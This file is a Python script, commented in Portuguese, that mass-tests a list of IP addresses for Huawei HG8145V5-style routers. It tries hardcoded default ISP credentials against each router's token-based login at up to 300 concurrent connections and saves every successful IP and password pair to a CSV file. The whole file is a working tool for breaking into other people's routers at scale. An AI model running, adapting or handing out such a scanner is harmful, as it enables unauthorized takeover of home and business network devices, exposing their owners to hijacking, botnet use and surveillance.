import asyncio
import httpx
import base64
import csv
import time
from datetime import datetime
from pathlib import Path

# ====================== CONFIGURAÇÕES OTIMIZADAS ======================
MAX_CONCURRENT = 300      # Pode subir para 250-300 se seu VPS tiver boa CPU/rede. Teste!
BATCH_SIZE = 1000         # Lotes maiores (menos overhead de gather + sleep)
TIMEOUT = httpx.Timeout(
    connect=4.0,   # Conexão rápida (a maioria dos roteadores responde em <2s ou falha)
    read=6.0,      # Leitura da resposta
    write=5.0,
    pool=3.0
)

CREDENTIALS = [
    ("telecomadmin", "admintelecom"),
    ("Epadmin", "adminEp"),
    ("Epuser", "userEp"),
    ("admin", "admin"),
]

async def validar_ip(client: httpx.AsyncClient, semaphore: asyncio.Semaphore, ip: str):
    async with semaphore:
        base_url = f"https://{ip}:80"
        headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "pt-BR,pt;q=0.9",
            "Origin": base_url,
            "Referer": f"{base_url}/",
        }

        for username, password in CREDENTIALS:
            try:
                # GET inicial (muitos roteadores respondem aqui)
                await client.get(base_url, headers=headers, timeout=TIMEOUT)

                # Get token
                token_resp = await client.post(
                    f"{base_url}/asp/GetRandCount.asp",
                    headers=headers, timeout=TIMEOUT
                )
                token = token_resp.text.strip().replace('\ufeff', '').replace('ï»¿', '').strip()

                password_b64 = base64.b64encode(password.encode('utf-8')).decode('utf-8')

                payload = {
                    "UserName": username,
                    "PassWord": password_b64,
                    "Language": "english",
                    "x.X_HW_Token": token
                }

                await client.post(f"{base_url}/login.cgi", data=payload, headers=headers, timeout=TIMEOUT)

                # Check se logou
                check = await client.get(f"{base_url}/index.asp", headers=headers, timeout=TIMEOUT)
                text = check.text.lower()

                if any(kw in text for kw in ["device information", "wan", "optical", "mainpage", "getmenuarray", "logout", "sair"]) or len(check.text) > 5000:
                    return {"ip": ip, "username": username, "password": password, "status": "Sucesso", "motivo": "OK"}

            except Exception:
                continue  # tenta próxima credencial

        return {"ip": ip, "username": "", "password": "", "status": "Falha", "motivo": "Falhou"}


async def main():
    ips_file = Path("ips37777.txt")
    if not ips_file.exists():
        print("❌ ips.txt não encontrado!")
        return

    with open(ips_file, "r", encoding="utf-8") as f:
        ips = [line.strip() for line in f if line.strip() and not line.startswith("#")]

    print(f"🚀 Iniciando validação de {len(ips)} roteadores")
    print(f"Concorrência máxima: {MAX_CONCURRENT} | Lotes de {BATCH_SIZE}\n")

    semaphore = asyncio.Semaphore(MAX_CONCURRENT)

    # Limits mais agressivos (importante quando IPs são todos diferentes)
    limits = httpx.Limits(
        max_connections=MAX_CONCURRENT * 2,
        max_keepalive_connections=MAX_CONCURRENT // 2,  # menos keepalive ajuda quando hosts são únicos
        keepalive_expiry=10.0
    )

    resultados = []
    success_count = 0
    start_time = time.time()

    async with httpx.AsyncClient(
        verify=False,
        limits=limits,
        timeout=TIMEOUT,
        http2=False  # http2 costuma piorar em cenários de muitos hosts diferentes
    ) as client:

        for i in range(0, len(ips), BATCH_SIZE):
            batch = ips[i:i + BATCH_SIZE]
            print(f"Processando lote {i//BATCH_SIZE + 1} ({len(batch)} IPs)...")

            tasks = [validar_ip(client, semaphore, ip) for ip in batch]
            batch_results = await asyncio.gather(*tasks, return_exceptions=True)

            for res in batch_results:
                if isinstance(res, dict):
                    resultados.append([res["ip"], res["username"], res["password"], res["status"], res["motivo"]])
                    if res["status"] == "Sucesso":
                        success_count += 1
                else:
                    # Exceção não tratada
                    ip_atual = batch[len(resultados) % len(batch)]
                    resultados.append([ip_atual, "", "", "Falha", "Exceção"])

            print(f" → Sucesso até agora: {success_count} | Processados: {len(resultados)}/{len(ips)}\n")

            # Delay bem menor (ou remova se quiser máximo velocidade)
            await asyncio.sleep(0.3)   # 300ms costuma ser suficiente

    # Salva CSV
    data_hora = datetime.now().strftime("%Y%m%d_%H%M")
    csv_file = f"validacao_hg8145v5_{data_hora}.csv"
    with open(csv_file, "w", newline="", encoding="utf-8") as f:
        writer = csv.writer(f)
        writer.writerow(["IP", "Username", "Password", "Status", "Motivo"])
        writer.writerows(resultados)

    duracao = time.time() - start_time
    print(f"\n✅ Concluído em {duracao/60:.1f} minutos!")
    print(f" Sucesso: {success_count} ({success_count/len(ips)*100:.1f}%)")
    print(f"📁 Resultados em: {csv_file}")


if __name__ == "__main__":
    asyncio.run(main())
